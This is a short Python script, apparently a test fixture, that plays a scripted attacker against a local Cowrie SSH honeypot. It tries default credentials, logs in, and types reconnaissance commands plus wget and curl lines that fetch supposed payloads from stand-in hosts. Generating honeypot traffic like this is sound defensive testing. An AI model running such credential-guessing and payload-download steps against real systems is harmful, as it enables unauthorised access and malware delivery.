"""SYNTHETIC attacker: a fixed script against the local Cowrie container only."""
import socket
import time

import paramiko

HOST, PORT = "cowrie", 2222
FAILED_LOGINS = [("root", "root"), ("root", "123456")]  # Cowrie's defaults reject these
GOOD_LOGIN = ("root", "synthetic-password")
COMMANDS = [
    "uname -a",
    "whoami",
    "cat /proc/cpuinfo",
    "wget http://example.com/synthetic.sh",
    "curl http://192.0.2.10/synthetic.bin",
    "echo synthetic-test > /tmp/marker",
]


def wait_for_cowrie():
    for _ in range(60):
        try:
            socket.create_connection((HOST, PORT), timeout=2).close()
            return
        except OSError:
            time.sleep(1)
    raise SystemExit("Cowrie did not start within 60 seconds")


def connect(user, password):
    client = paramiko.SSHClient()
    # Accept any host key: the only target is our own throwaway honeypot.
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    client.connect(HOST, PORT, user, password, look_for_keys=False, allow_agent=False, timeout=10)
    return client


wait_for_cowrie()
for user, password in FAILED_LOGINS:
    try:
        connect(user, password).close()
    except paramiko.AuthenticationException:
        print("login rejected, as expected")
    else:
        raise SystemExit("a login that should fail succeeded")

client = connect(*GOOD_LOGIN)
print("login accepted")
shell = client.invoke_shell()  # one interactive session, like a person typing
for command in COMMANDS + ["exit"]:
    time.sleep(2)  # Cowrie needs a moment between lines
    shell.sendall(command + "\n")
    print("sent:", command)
time.sleep(2)
client.close()
